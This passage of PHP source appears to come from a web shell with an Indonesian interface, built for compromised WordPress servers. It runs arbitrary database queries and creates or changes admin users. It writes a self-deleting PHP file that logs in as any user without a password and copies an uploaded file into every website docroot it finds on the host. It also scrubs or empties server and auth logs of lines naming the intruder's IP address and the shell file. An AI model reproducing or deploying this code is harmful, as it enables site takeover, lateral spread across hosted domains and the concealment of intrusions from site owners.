                            $gid = wpsx_db_select($wpsx_db, "SELECT ID FROM `{$wpsx_prefix}users` WHERE user_login='" . wpsx_db_esc($wpsx_db, $ulogin) . "' ORDER BY ID DESC LIMIT 1");
                            $uid = ($gid['ok'] && !empty($gid['rows'])) ? (int)$gid['rows'][0]['ID'] : 0;
                            if ($uid > 0) {
                                $ckey = wpsx_db_esc($wpsx_db, $wpsx_prefix . 'capabilities');
                                $lkey = wpsx_db_esc($wpsx_db, $wpsx_prefix . 'user_level');
                                $cval = wpsx_db_esc($wpsx_db, serialize(array($urole => true)));
                                wpsx_db_exec($wpsx_db, "INSERT INTO `{$wpsx_prefix}usermeta` (user_id, meta_key, meta_value) VALUES ($uid, '$ckey', '$cval')");
                                wpsx_db_exec($wpsx_db, "INSERT INTO `{$wpsx_prefix}usermeta` (user_id, meta_key, meta_value) VALUES ($uid, '$lkey', '" . (int)$roles[$urole] . "')");
                                $wpsx_db_msg = 'User dibuat: #' . $uid . ' ' . $ulogin . ' (' . $urole . ').'; $wpsx_db_ok = true;
                            } else {
                                $wpsx_db_msg = 'User dibuat, tapi ID gagal dibaca (cek tabel users).'; $wpsx_db_ok = false;
                            }
                        }
                    }
                }
            }
        } elseif ($wpsx_act === 'wp_user_save') {
            if (!$wpsx_db['ok']) {
                $wpsx_db_msg = 'DB error: ' . $wpsx_db['err']; $wpsx_db_ok = false;
            } else {
                $uid = isset($_POST['wp_uid']) ? (int)$_POST['wp_uid'] : 0;
                $uemail = isset($_POST['wp_uemail']) ? trim((string)$_POST['wp_uemail']) : '';
                $udisplay = isset($_POST['wp_udisplay']) ? trim((string)$_POST['wp_udisplay']) : '';
                $upass = isset($_POST['wp_upass']) ? (string)$_POST['wp_upass'] : '';
                $urole = isset($_POST['wp_urole']) ? (string)$_POST['wp_urole'] : '';
                $roles = wpsx_wp_roles();
                if ($uid <= 0) {
                    $wpsx_db_msg = 'User ID tidak valid.'; $wpsx_db_ok = false;
                } elseif ($uemail !== '' && !preg_match('/^[^@\s]+@[^@\s]+\.[^@\s]+$/', $uemail)) {
                    $wpsx_db_msg = 'Format email tidak valid.'; $wpsx_db_ok = false;
                } else {
                    $sets = array();
                    if ($uemail !== '') $sets[] = "user_email='" . wpsx_db_esc($wpsx_db, $uemail) . "'";
                    if ($udisplay !== '') $sets[] = "display_name='" . wpsx_db_esc($wpsx_db, $udisplay) . "'";
                    if ($upass !== '') $sets[] = "user_pass='" . wpsx_db_esc($wpsx_db, wpsx_wp_hash_password($wpsx_root, $upass)) . "'";
                    $errs = array();
                    if ($sets) {
                        $up = wpsx_db_exec($wpsx_db, "UPDATE `{$wpsx_prefix}users` SET " . implode(', ', $sets) . " WHERE ID=$uid");
                        if (!$up[0]) $errs[] = $up[1];
                    }
                    if (isset($roles[$urole])) {
                        $ckey = wpsx_db_esc($wpsx_db, $wpsx_prefix . 'capabilities');
                        $lkey = wpsx_db_esc($wpsx_db, $wpsx_prefix . 'user_level');
                        $cval = wpsx_db_esc($wpsx_db, serialize(array($urole => true)));
                        $chk = wpsx_db_select($wpsx_db, "SELECT umeta_id FROM `{$wpsx_prefix}usermeta` WHERE user_id=$uid AND meta_key='$ckey' LIMIT 1");
                        if ($chk['ok'] && !empty($chk['rows'])) {
                            $r1 = wpsx_db_exec($wpsx_db, "UPDATE `{$wpsx_prefix}usermeta` SET meta_value='$cval' WHERE user_id=$uid AND meta_key='$ckey'");
                        } else {
                            $r1 = wpsx_db_exec($wpsx_db, "INSERT INTO `{$wpsx_prefix}usermeta` (user_id, meta_key, meta_value) VALUES ($uid, '$ckey', '$cval')");
                        }
                        if (!$r1[0]) $errs[] = $r1[1];
                        $lv = (int)$roles[$urole];
                        $chk2 = wpsx_db_select($wpsx_db, "SELECT umeta_id FROM `{$wpsx_prefix}usermeta` WHERE user_id=$uid AND meta_key='$lkey' LIMIT 1");
                        if ($chk2['ok'] && !empty($chk2['rows'])) {
                            wpsx_db_exec($wpsx_db, "UPDATE `{$wpsx_prefix}usermeta` SET meta_value='$lv' WHERE user_id=$uid AND meta_key='$lkey'");
                        } else {
                            wpsx_db_exec($wpsx_db, "INSERT INTO `{$wpsx_prefix}usermeta` (user_id, meta_key, meta_value) VALUES ($uid, '$lkey', '$lv')");
                        }
                    }
                    if ($errs) {
                        $wpsx_db_msg = 'Gagal simpan user: ' . implode('; ', $errs); $wpsx_db_ok = false;
                    } else {
                        $wpsx_db_msg = 'User #' . $uid . ' diupdate' . ($upass !== '' ? ' (password diganti)' : '') . ($urole !== '' && isset($roles[$urole]) ? ', role: ' . $urole : '') . '.';
                        $wpsx_db_ok = true;
                    }
                }
            }
        } elseif ($wpsx_act === 'wp_user_delete') {
            if (!$wpsx_db['ok']) {
                $wpsx_db_msg = 'DB error: ' . $wpsx_db['err']; $wpsx_db_ok = false;
            } else {
                $uid = isset($_POST['wp_uid']) ? (int)$_POST['wp_uid'] : 0;
                if ($uid <= 0) { $wpsx_db_msg = 'User ID tidak valid.'; $wpsx_db_ok = false; }
                else {
                    wpsx_db_exec($wpsx_db, "DELETE FROM `{$wpsx_prefix}usermeta` WHERE user_id=$uid");
                    $d = wpsx_db_exec($wpsx_db, "DELETE FROM `{$wpsx_prefix}users` WHERE ID=$uid");
                    if ($d[0]) { $wpsx_db_msg = 'User #' . $uid . ' dihapus (users + usermeta).'; $wpsx_db_ok = true; }
                    else { $wpsx_db_msg = 'Gagal hapus user: ' . $d[1]; $wpsx_db_ok = false; }
                }
            }
        } elseif ($wpsx_act === 'wp_db_query') {
            if (!$wpsx_db['ok']) {
                $wpsx_db_msg = 'DB error: ' . $wpsx_db['err']; $wpsx_db_ok = false;
            } else {
                $q = isset($_POST['wp_sql']) ? trim((string)$_POST['wp_sql']) : '';
                $wpsx_q_sql = $q;
                if ($q === '') {
                    $wpsx_db_msg = 'Query kosong.'; $wpsx_db_ok = false;
                } elseif (preg_match('/^\s*(select|show|describe|desc|explain)\b/i', $q)) {
                    $r = wpsx_db_select($wpsx_db, $q);
                    if (!$r['ok']) { $wpsx_db_msg = 'Query error: ' . $r['err']; $wpsx_db_ok = false; }
                    else { $wpsx_q_rows = $r['rows']; $wpsx_db_msg = 'OK: ' . count($r['rows']) . ' baris.'; $wpsx_db_ok = true; }
                } else {
                    $r = wpsx_db_exec($wpsx_db, $q);
                    if (!$r[0]) { $wpsx_db_msg = 'Query error: ' . $r[1]; $wpsx_db_ok = false; }
                    else {
                        $aff = ($wpsx_db['kind'] === 'mysqli') ? (int)@$wpsx_db['db']->affected_rows : null;
                        $wpsx_db_msg = 'Query OK' . ($aff !== null ? ' (' . $aff . ' baris terpengaruh)' : '') . '.';
                        $wpsx_db_ok = true;
                    }
                }
            }
        } elseif ($wpsx_act === 'wp_db_row_insert' || $wpsx_act === 'wp_db_row_save' || $wpsx_act === 'wp_db_row_delete') {
            if (!$wpsx_db['ok']) {
                $wpsx_db_msg = 'DB error: ' . $wpsx_db['err']; $wpsx_db_ok = false;
            } else {
                $tbl = isset($_POST['wp_table']) ? (string)$_POST['wp_table'] : '';
                $st = wpsx_db_columns($wpsx_db, $tbl);
                if (!$st['ok']) {
                    $wpsx_db_msg = 'Tabel tidak valid: ' . $st['err']; $wpsx_db_ok = false;
                } elseif (!wpsx_db_table_ok($wpsx_db, $tbl)) {
                    $wpsx_db_msg = 'Tabel tidak ada di database.'; $wpsx_db_ok = false;
                } else {
                    $colinfo = array();
                    foreach ($st['cols'] as $c) $colinfo[(string)$c['Field']] = $c;
                    if ($wpsx_act === 'wp_db_row_delete' || $wpsx_act === 'wp_db_row_save') {
                        $pk_col = isset($_POST['wp_pk_col']) ? (string)$_POST['wp_pk_col'] : '';
                        $pk_val = isset($_POST['wp_pk_val']) ? (string)$_POST['wp_pk_val'] : '';
                        if ($pk_col === '' || !isset($colinfo[$pk_col])) {
                            $wpsx_db_msg = 'Kolom primary key tidak valid.'; $wpsx_db_ok = false;
                        } elseif ($wpsx_act === 'wp_db_row_delete') {
                            $d = wpsx_db_exec($wpsx_db, "DELETE FROM `$tbl` WHERE `$pk_col`='" . wpsx_db_esc($wpsx_db, $pk_val) . "' LIMIT 1");
                            if ($d[0]) {
                                $aff = ($wpsx_db['kind'] === 'mysqli') ? (int)@$wpsx_db['db']->affected_rows : null;
                                $wpsx_db_msg = 'Baris dihapus' . ($aff !== null ? ' (' . $aff . ' baris)' : '') . ' dari ' . $tbl . '.';
                                $wpsx_db_ok = true;
                            } else { $wpsx_db_msg = 'Gagal hapus baris: ' . $d[1]; $wpsx_db_ok = false; }
                        } else {
                            $fields = isset($_POST['f']) && is_array($_POST['f']) ? $_POST['f'] : array();
                            $nulls = isset($_POST['nul']) && is_array($_POST['nul']) ? $_POST['nul'] : array();
                            $sets = array();
                            foreach ($fields as $cn => $cv) {
                                $cn = (string)$cn;
                                if (!isset($colinfo[$cn])) continue;
                                if (isset($nulls[$cn])) $sets[] = "`$cn`=NULL";
                                else $sets[] = "`$cn`='" . wpsx_db_esc($wpsx_db, is_array($cv) ? '' : (string)$cv) . "'";
                            }
                            if (!$sets) { $wpsx_db_msg = 'Tidak ada kolom untuk disimpan.'; $wpsx_db_ok = false; }
                            else {
                                $u = wpsx_db_exec($wpsx_db, "UPDATE `$tbl` SET " . implode(', ', $sets) . " WHERE `$pk_col`='" . wpsx_db_esc($wpsx_db, $pk_val) . "' LIMIT 1");
                                if ($u[0]) {
                                    $aff = ($wpsx_db['kind'] === 'mysqli') ? (int)@$wpsx_db['db']->affected_rows : null;
                                    $wpsx_db_msg = 'Baris diupdate' . ($aff !== null ? ' (' . $aff . ' baris berubah)' : '') . ' di ' . $tbl . '.';
                                    $wpsx_db_ok = true;
                                } else { $wpsx_db_msg = 'Gagal update baris: ' . $u[1]; $wpsx_db_ok = false; }
                            }
                        }
                    } else {
                        $fields = isset($_POST['f']) && is_array($_POST['f']) ? $_POST['f'] : array();
                        $nulls = isset($_POST['nul']) && is_array($_POST['nul']) ? $_POST['nul'] : array();
                        $cols = array(); $vals = array();
                        foreach ($fields as $cn => $cv) {
                            $cn = (string)$cn;
                            if (!isset($colinfo[$cn])) continue;
                            if (stripos(isset($colinfo[$cn]['Extra']) ? (string)$colinfo[$cn]['Extra'] : '', 'auto_increment') !== false) continue;
                            $cols[] = "`$cn`";
                            if (isset($nulls[$cn])) $vals[] = 'NULL';
                            else $vals[] = "'" . wpsx_db_esc($wpsx_db, is_array($cv) ? '' : (string)$cv) . "'";
                        }
                        if (!$cols) { $wpsx_db_msg = 'Tidak ada kolom untuk diisi.'; $wpsx_db_ok = false; }
                        else {
                            $ins = wpsx_db_exec($wpsx_db, "INSERT INTO `$tbl` (" . implode(', ', $cols) . ") VALUES (" . implode(', ', $vals) . ")");
                            if ($ins[0]) {
                                $last = 0;
                                if ($wpsx_db['kind'] === 'mysqli') $last = (int)$wpsx_db['db']->insert_id;
                                $wpsx_db_msg = 'Baris baru ditambahkan ke ' . $tbl . ($last > 0 ? ' (insert_id ' . $last . ')' : '') . '.';
                                $wpsx_db_ok = true;
                            } else { $wpsx_db_msg = 'Gagal insert baris: ' . $ins[1]; $wpsx_db_ok = false; }
                        }
                    }
                }
            }
        } elseif ($wpsx_act === 'wp_login_make') {
            $uid = isset($_POST['wp_uid']) ? (int)$_POST['wp_uid'] : 0;
            if ($uid <= 0) {
                $wpsx_login_msg = 'User ID tidak valid.'; $wpsx_login_ok = false;
            } else {
                $token = bin2hex(random_bytes(16));
                $fname = 'wp_shell_login_' . bin2hex(random_bytes(4)) . '.php';
                $fpath = $wpsx_root . DIRECTORY_SEPARATOR . $fname;
                $tpl = array(
                    '<?php',
                    '$t = isset($_GET["t"]) ? (string)$_GET["t"] : "";',
                    'if ($t !== "__TOKEN__") { header("HTTP/1.1 403 Forbidden"); echo "forbidden"; exit; }',
                    'require dirname(__FILE__) . "/wp-load.php";',
                    '$uid = __UID__;',
                    '$u = get_user_by("id", $uid);',
                    'if (!$u) { wp_die("user not found"); }',
                    'wp_set_current_user($uid, $u->user_login);',
                    'wp_set_auth_cookie($uid, true, is_ssl());',
                    '@unlink(__FILE__);',
                    'wp_safe_redirect(admin_url());',
                    'exit;',
                );
                $code = implode("\n", $tpl) . "\n";
                $code = str_replace(array('__TOKEN__', '__UID__'), array($token, (string)$uid), $code);
                if (@file_put_contents($fpath, $code) === false) {
                    $wpsx_login_msg = 'Gagal tulis file login di root WP (tidak writable).'; $wpsx_login_ok = false;
                } else {
                    $base = '';
                    $homeG = wpsx_option_get($wpsx_db, $wpsx_prefix, 'home');
                    if ($homeG['ok'] && $homeG['found'] && preg_match('#^https?://#i', $homeG['value'])) $base = rtrim($homeG['value'], '/') . '/';
                    if ($base === '') $base = wpsx_path_url($wpsx_root);
                    $wpsx_login_link = $base . $fname . '?t=' . $token;
                    $wpsx_login_msg = 'Link login dibuat (sekali pakai, file otomatis kehapus setelah dipakai): ' . $fname;
                    $wpsx_login_ok = true;
                }
            }
        } elseif ($wpsx_act === 'wp_login_clean') {
            $n = 0;
            foreach ((array)@glob($wpsx_root . DIRECTORY_SEPARATOR . 'wp_shell_login_*.php') as $lf) {
                if (@is_file($lf) && @unlink($lf)) $n++;
            }
            $wpsx_login_msg = 'File login sementara dihapus: ' . $n . '.'; $wpsx_login_ok = true;
        }
    }
}
?>
<?php if ($tab === 'domain'): ?>
<div class="box">
    <div class="name">Domain Detect</div>
    <div class="muted" style="margin-bottom:10px;">
        Scan vhost Apache/Nginx.
    </div>
    <form method="post">
        <input type="hidden" name="action" value="domain_detect">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <input type="submit" class="btn btn-green" value="Deteksi Domain">
    </form>
    <?php if ($detect_error !== ''): ?>
        <div class="msg" style="color:#ff9da7;margin-top:10px;"><?php echo h($detect_error); ?></div>
    <?php endif; ?>
    <?php if ($domain_scan_done): ?>
        <div style="margin-top:12px;">
            <?php if (!$domain_rows): ?>
                <div class="msg">Tidak ada domain/docroot yang terdeteksi.</div>
            <?php else: ?>
                <div class="muted" style="margin-bottom:6px;">Terdeteksi <b style="color:#7ee787;"><?php echo count($domain_rows); ?></b> docroot:
                    <?php $dom_copy = array(); foreach ($domain_rows as $dc) { if (!empty($dc['domain']) && !in_array($dc['domain'], $dom_copy)) $dom_copy[] = $dc['domain']; if (!empty($dc['aliases'])) { foreach ((array)$dc['aliases'] as $da) { if ($da !== '' && !in_array($da, $dom_copy)) $dom_copy[] = $da; } } } ?>
                    <?php if ($dom_copy): ?><button type="button" class="btn" style="margin-left:8px;padding:2px 8px;font-size:10px;" onclick="widCopyText(this, <?php echo h(json_encode(implode("\n", $dom_copy))); ?>, 'tersalin')">Salin semua domain</button><?php endif; ?>
                </div>
                <table>
                    <thead><tr><th>Domain</th><th>Docroot</th><th>Writable</th><th>Source</th></tr></thead>
                    <tbody>
                    <?php foreach ($domain_rows as $dr): ?>
                        <tr>
                            <td>
                                <?php echo h($dr['domain']); ?>
                                <button type="button" class="btn" style="padding:1px 6px;font-size:10px;" onclick="widCopyText(this, <?php echo h(json_encode($dr['domain'])); ?>, 'copied')">copy</button>
                                <?php if (!empty($dr['aliases'])): ?><br><small style="color:#8e99ab;"><?php foreach ((array)$dr['aliases'] as $daI => $daV): ?><?php echo $daI > 0 ? ', ' : ''; ?><?php echo h($daV); ?> <button type="button" class="btn" style="padding:0 4px;font-size:9px;" onclick="widCopyText(this, <?php echo h(json_encode($daV)); ?>, 'ok')">copy</button><?php endforeach; ?></small><?php endif; ?>
                                <?php if (!empty($dr['current'])): ?> <small style="color:#e3b341;">(aktif)</small><?php endif; ?>
                            </td>
                            <td style="word-break:break-all;font-family:Consolas,monospace;font-size:11px;"><?php echo h($dr['docroot']); ?></td>
                            <td><?php echo $dr['writable'] ? '<span style="color:#7ee787;">Ya</span>' : '<span style="color:#ff7b72;">Tidak</span>'; ?></td>
                            <td style="font-size:11px;"><?php echo h($dr['source']); ?></td>
                        </tr>
                    <?php endforeach; ?>
                    </tbody>
                </table>
            <?php endif; ?>
        </div>
    <?php endif; ?>
</div>

<div class="box">
    <div class="name">Deploy Massal</div>
    <div class="muted" style="margin-bottom:10px;">
        Salin satu file ke semua docroot.
    </div>
    <form method="post" enctype="multipart/form-data">
        <input type="hidden" name="action" value="deploy_massal">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <input type="file" name="deploy_file" required>
        <input type="submit" class="btn btn-red" value="Deploy" onclick="return confirm('Deploy file ini ke semua docroot?');">
    </form>
    <?php if ($deploy_done): ?>
        <?php if ($deploy_summary !== ''): ?><div class="msg" style="margin-top:10px;"><?php echo h($deploy_summary); ?></div><?php endif; ?>
        <?php if ($deploy_report): ?>
            <?php $copyUrls = array(); foreach ($deploy_report as $cr) { if ($cr['url'] !== '-') $copyUrls[] = 'http://' . $cr['url']; } ?>
            <?php if ($copyUrls): ?>
                <div style="margin-top:8px;"><button type="button" class="btn" onclick="widCopyText(this, <?php echo h(json_encode(implode("\n", $copyUrls))); ?>, 'tersalin')">Salin Semua URL</button></div>
            <?php endif; ?>
            <div style="margin-top:10px;">
                <table>
                    <thead><tr><th>Domain</th><th>URL</th><th>Docroot</th><th>Status</th><th>Detail</th></tr></thead>
                    <tbody>
                    <?php foreach ($deploy_report as $rr): ?>
                        <tr>
                            <td><?php echo h($rr['domain']); ?></td>
                            <td style="word-break:break-all;">
                                <?php if ($rr['url'] !== '-'): ?>
                                    <a href="http://<?php echo h($rr['url']); ?>" target="_blank" rel="noopener"><?php echo h($rr['url']); ?></a>
                                    <button type="button" class="btn" onclick="widCopyText(this, <?php echo h(json_encode('http://' . $rr['url'])); ?>, 'tersalin')" style="padding:2px 6px;font-size:10px;">copy</button>
                                <?php else: ?>-<?php endif; ?>
                            </td>
                            <td style="word-break:break-all;font-family:Consolas,monospace;font-size:11px;"><?php echo h($rr['docroot']); ?></td>
                            <td><?php echo $rr['status'] === 'ok' ? '<span style="color:#7ee787;">OK</span>' : h($rr['status']); ?></td>
                            <td style="font-size:11px;"><?php echo h($rr['detail']); ?></td>
                        </tr>
                    <?php endforeach; ?>
                    </tbody>
                </table>
            </div>
        <?php endif; ?>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'hunt'): ?>
<?php
$hs_mode = ($hunt_state && isset($hunt_state['mode'])) ? (string)$hunt_state['mode'] : 'name';
$hs_pat = ($hunt_state && isset($hunt_state['pattern'])) ? (string)$hunt_state['pattern'] : '';
$hs_ext = ($hunt_state && array_key_exists('ext', $hunt_state)) ? (string)$hunt_state['ext'] : 'php';
$hs_skip = $hunt_state ? !empty($hunt_state['skip']) : true;
$hs_hidden = $hunt_state ? !empty($hunt_state['hidden']) : false;
?>
<div class="box">
    <div class="name">Search &amp; Hunt</div>
    <div class="muted" style="margin-bottom:10px;">
        File Finder, name, time, code.
    </div>
    <?php if ($hunt_error !== ''): ?>
        <div class="msg" style="color:#ff9da7;"><?php echo $hunt_error; ?></div>
    <?php endif; ?>
    <?php if (!empty($hunt_notice)): ?>
        <div class="msg" style="color:<?php echo $hunt_notice_ok ? '#7ee787' : '#ff9da7'; ?>;"><?php echo h($hunt_notice); ?></div>
    <?php endif; ?>
    <form method="post">
        <input type="hidden" name="action" value="hunt_scan">
        <div class="form-grid">
            <div class="full"><div class="muted" style="margin-bottom:4px;">Root directory:</div>
                <input type="text" name="hroot" value="<?php echo h($hunt_state ? $hunt_state['root'] : $cwd_real); ?>" autocomplete="off"></div>
            <div><div class="muted" style="margin-bottom:4px;">Mode:</div>
                <select name="hmode" style="width:100%;background:#0f1117;color:#e6edf3;border:1px solid #30363d;padding:7px 28px 7px 9px;border-radius:6px;">
                    <option value="name"<?php echo $hs_mode === 'name' ? ' selected' : ''; ?>>Nama file</option>
                    <option value="content"<?php echo $hs_mode === 'content' ? ' selected' : ''; ?>>Isi file</option>
                    <option value="recent"<?php echo $hs_mode === 'recent' ? ' selected' : ''; ?>>Terbaru (mtime)</option>
                    <option value="hunter"<?php echo $hs_mode === 'hunter' ? ' selected' : ''; ?>>Hunter (shell)</option>
                </select></div>
            <div><div class="muted" style="margin-bottom:4px;">Pattern / keyword:</div>
                <input type="text" name="hpattern" value="<?php echo h($hs_pat); ?>" autocomplete="off" placeholder="mis: config / password / eval"></div>
            <div><div class="muted" style="margin-bottom:4px;">Ext (pisah koma, kosong = semua):</div>
                <input type="text" name="hext" value="<?php echo h($hs_ext); ?>" autocomplete="off"></div>
            <div class="full" style="display:flex;align-items:center;gap:16px;flex-wrap:wrap;margin-top:6px;">
                <label style="display:flex;align-items:center;gap:6px;"><input type="checkbox" name="hskip" value="1"<?php echo $hs_skip ? ' checked' : ''; ?>> <span class="muted">skip node_modules/vendor/.git/cache</span></label>
                <label style="display:flex;align-items:center;gap:6px;"><input type="checkbox" name="hhidden" value="1"<?php echo $hs_hidden ? ' checked' : ''; ?>> <span class="muted">cari hidden file (berawalan .)</span></label>
            </div>
        </div>
        <div style="margin-top:10px;"><input type="submit" class="btn btn-green" value="Scan"></div>
    </form>
</div>
<?php if ($hunt_state && isset($hunt_state['rows'])): ?>
<div class="box">
    <div class="muted" style="margin-bottom:8px;">
        <b style="color:#7ee787;"><?php echo count($hunt_state['rows']); ?></b> hasil ·
        <?php echo (int)$hunt_state['scanned']; ?> file dipindai ·
        <?php echo h($hunt_state['elapsed']); ?>s<?php echo $hunt_state['truncated'] ? ' · <span style="color:#e3b341;">dipotong (budget/limit)</span>' : ''; ?>
        <?php if (!empty($hunt_state['rows'])): ?>
            <button type="button" class="btn" style="margin-left:8px;" onclick="widCopyText(this, <?php echo h(json_encode(implode("\n", array_map('rct52_row_path', $hunt_state['rows'])))); ?>, 'tersalin')">Salin semua path</button>
        <?php endif; ?>
    </div>
    <form method="post" id="huntBulkForm" style="margin:0;">
        <input type="hidden" name="action" value="hunt_bulk">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <input type="hidden" name="bulk_do" id="huntBulkDo" value="">
        <div style="display:flex;flex-wrap:wrap;align-items:center;gap:8px;margin:0 0 10px 0;padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
            <span class="muted">Aksi massal:</span>
            <label class="muted" style="display:flex;align-items:center;gap:5px;">CHMOD
                <input type="text" name="bulk_mode" value="644" inputmode="numeric" maxlength="4" style="width:72px;background:#0d1117;color:#e6edf3;border:1px solid #30363d;padding:5px 7px;border-radius:5px;font-family:Consolas,monospace;">
            </label>
            <button type="button" class="btn btn-green" onclick="whHuntSubmit('chmod')">CHMOD terpilih</button>
            <button type="button" class="btn btn-red" onclick="whHuntSubmit('delete')">Hapus terpilih</button>
            <span class="muted" id="huntSelCount" style="margin-left:auto;">0 dipilih</span>
        </div>
        <table>
            <thead><tr><th style="width:30px;"><input type="checkbox" id="huntSelAll" title="Pilih semua" onclick="whHuntToggleAll(this)"></th><th>File</th><th>Size</th><th>Modified</th><th>Match</th><th>Aksi</th></tr></thead>
            <tbody>
            <?php $hshown = 0; foreach ($hunt_state['rows'] as $hr): if (!@file_exists($hr['path'])) continue; $hshown++; ?>
                <tr>
                    <td><input type="checkbox" class="hunt-pick" name="paths[]" value="<?php echo h($hr['path']); ?>" onclick="whHuntCount()"></td>
                    <td style="word-break:break-all;font-family:Consolas,monospace;font-size:11px;"><?php echo h($hr['path']); ?></td>
                    <td style="white-space:nowrap;"><?php echo h(format_size($hr['size'])); ?></td>
                    <td style="white-space:nowrap;font-size:11px;"><?php echo h(date('Y-m-d H:i', $hr['mtime'])); ?></td>
                    <td style="font-size:11px;max-width:340px;">
                        <?php if (!empty($hr['sig'])): ?><span style="color:#e3b341;">[<?php echo h($hr['sig']); ?>]</span> <?php endif; ?>
                        <?php if ($hr['line'] > 0): ?><span style="color:#8e99ab;">L<?php echo (int)$hr['line']; ?>:</span> <?php endif; ?>
                        <?php if ($hr['snippet'] !== ''): ?><code><?php echo h($hr['snippet']); ?></code><?php endif; ?>
                    </td>
                    <td class="quick" style="white-space:nowrap;">
                        <a class="btn" href="?view=<?php echo urlencode($hr['path']); ?>&tab=hunt&path=<?php echo urlencode($cwd_real); ?>">Lihat</a>
                        <a class="btn" href="?edit=<?php echo urlencode($hr['path']); ?>&tab=hunt&path=<?php echo urlencode($cwd_real); ?>">Edit</a>
                        <a class="btn" href="?download=<?php echo urlencode($hr['path']); ?>">DL</a>
                        <a class="btn btn-red" href="?delete_path=<?php echo urlencode($hr['path']); ?>&tab=hunt&path=<?php echo urlencode($cwd_real); ?>" onclick="return confirm('Hapus file ini permanen?');">Hapus</a>
                    </td>
                </tr>
            <?php endforeach; if ($hshown === 0): ?>
                <tr><td colspan="6" class="muted">Tidak ada hasil (atau semua file hasil sudah dihapus).</td></tr>
            <?php endif; ?>
            </tbody>
        </table>
    </form>
</div>
<?php endif; ?>
<script>
(function(){
    function picks(){ return document.querySelectorAll('#huntBulkForm input[name="paths[]"]:checked'); }
    function boxes(){ return document.querySelectorAll('#huntBulkForm input[name="paths[]"]'); }
    window.whHuntCount = function(){
        var n = picks().length, el = document.getElementById('huntSelCount');
        if (el) el.textContent = n + ' dipilih';
        var all = document.getElementById('huntSelAll');
        if (all) all.checked = boxes().length > 0 && n === boxes().length;
        return n;
    };
    window.whHuntToggleAll = function(cb){
        var b = boxes(); for (var i = 0; i < b.length; i++) b[i].checked = cb.checked; whHuntCount();
    };
    window.whHuntSubmit = function(op){
        var n = whHuntCount();
        if (!n) { alert('Pilih minimal satu file dulu.'); return; }
        if (op === 'delete') {
            if (!confirm('Hapus ' + n + ' file terpilih secara PERMANEN?')) return;
        } else {
            var mEl = document.querySelector('#huntBulkForm input[name="bulk_mode"]');
            var m = mEl ? (mEl.value.replace(/[^0-7]/g, '') || '644') : '644';
            if (!confirm('CHMOD ' + n + ' file terpilih ke mode ' + m + '?')) return;
        }
        document.getElementById('huntBulkDo').value = op;
        document.getElementById('huntBulkForm').submit();
    };
})();
</script>
<?php endif; ?>
<?php if ($tab === 'logs'): ?>
<?php
$log_cands = array();
$elog = @ini_get('error_log');
if ($elog && $elog !== 'syslog') $log_cands[] = $elog;
$log_globs = array(
    dirname(__FILE__) . '/error_log',
    dirname(__FILE__) . '/*.log',
    dirname(dirname(__FILE__)) . '/logs/*',
    '/var/log/apache2/*.log',
    '/var/log/httpd/*.log',
    '/var/log/nginx/*.log',
    '/var/log/php*.log',
    '/var/log/messages',
    '/var/log/syslog',
    '/var/log/auth.log',
    '/var/log/secure',
    '/usr/local/apache/logs/*',
    '/usr/local/lsws/logs/*',
    '/home/*/logs/*',
    '/home/*/access-logs/*',
    '/var/www/*/logs/*',
);
$lg_home = rct_home();
if ($lg_home !== '') $log_globs[] = $lg_home . '/logs/*';
foreach ($log_globs as $lg) {
    $hits = @glob($lg);
    if (is_array($hits)) { foreach ($hits as $hx) { $log_cands[] = $hx; } }
}
$log_rows = array(); $lg_seen = array();
foreach ($log_cands as $lx) {
    $lx = str_replace('\\', '/', $lx);
    if (isset($lg_seen[$lx]) || !@is_file($lx)) continue;
    $lg_seen[$lx] = 1;
    $log_rows[] = array('p' => $lx, 's' => @filesize($lx), 'm' => @filemtime($lx), 'w' => @is_writable($lx));
}
usort($log_rows, 'rct52_usort_m');
$log_rows = array_slice($log_rows, 0, 60);
$lg_tail = isset($_GET['tail']) ? (string)$_GET['tail'] : '';
$lg_pre = isset($_GET['log']) ? (string)$_GET['log'] : $lg_tail;
$lg_ips = array();
if (!empty($_SERVER['REMOTE_ADDR'])) $lg_ips[] = $_SERVER['REMOTE_ADDR'];
if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) $lg_ips[] = $_SERVER['HTTP_X_FORWARDED_FOR'];
$lg_defpat = implode(', ', array_merge(array_values(array_unique($lg_ips)), array(basename(__FILE__), '.rct_')));
?>
<div class="box">
    <div class="name">Logs &amp; Cleanup</div>
    <div class="muted" style="margin-bottom:10px;">Ketemu <?php echo count($log_rows); ?> file log. Tail, scrub baris yang nyebut kita, atau kosongin — backup <code>.rct_bak</code> otomatis dibuat.</div>
    <?php if ($lg_tail !== '' && @is_file($lg_tail) && @is_readable($lg_tail)): ?>
    <div style="margin-bottom:14px;">
        <b>Tail 300 baris: <code><?php echo h($lg_tail); ?></code></b>
        <pre style="background:#0a0e14; padding:10px; margin-top:6px; max-height:420px; overflow:auto; font-size:11px; white-space:pre-wrap; word-break:break-all;"><?php echo h(rct_tail($lg_tail, 300)); ?></pre>
        <a class="btn" href="?tab=logs&path=<?php echo urlencode($cwd_real); ?>">Tutup tail</a>
    </div>
    <?php endif; ?>
    <?php if ($log_rows): ?>
    <form method="post" id="logsBulkForm" style="margin-bottom:10px;">
        <input type="hidden" name="logs_action" value="bulk">
        <input type="hidden" name="log_bulk_op" id="logBulkOp" value="">
        <div style="display:flex;flex-wrap:wrap;align-items:center;gap:8px;padding:8px 10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
            <span class="muted">Aksi massal log:</span>
            <input type="text" name="log_pattern" id="logBulkPat" placeholder="pattern scrub (pisah koma)" style="width:220px;font-size:11px;font-family:Consolas,monospace;background:#0d1117;color:#e6edf3;border:1px solid #30363d;padding:5px 7px;border-radius:5px;">
            <button type="button" class="btn btn-green" onclick="logsBulkSubmit('scrub')">Scrub terpilih</button>
            <button type="button" class="btn btn-red" onclick="logsBulkSubmit('truncate')">Kosongkan terpilih</button>
            <span class="muted" id="logSelCount" style="margin-left:auto;">0 dipilih</span>
        </div>
    </form>
    <table>
        <thead><tr><th style="width:30px;"><input type="checkbox" id="logSelAll" title="Pilih semua" onclick="logsBulkToggleAll(this)"></th><th>File</th><th>Size</th><th>Modified</th><th>W</th><th>Aksi</th></tr></thead>
        <tbody>
        <?php foreach ($log_rows as $lr): ?>
            <tr>
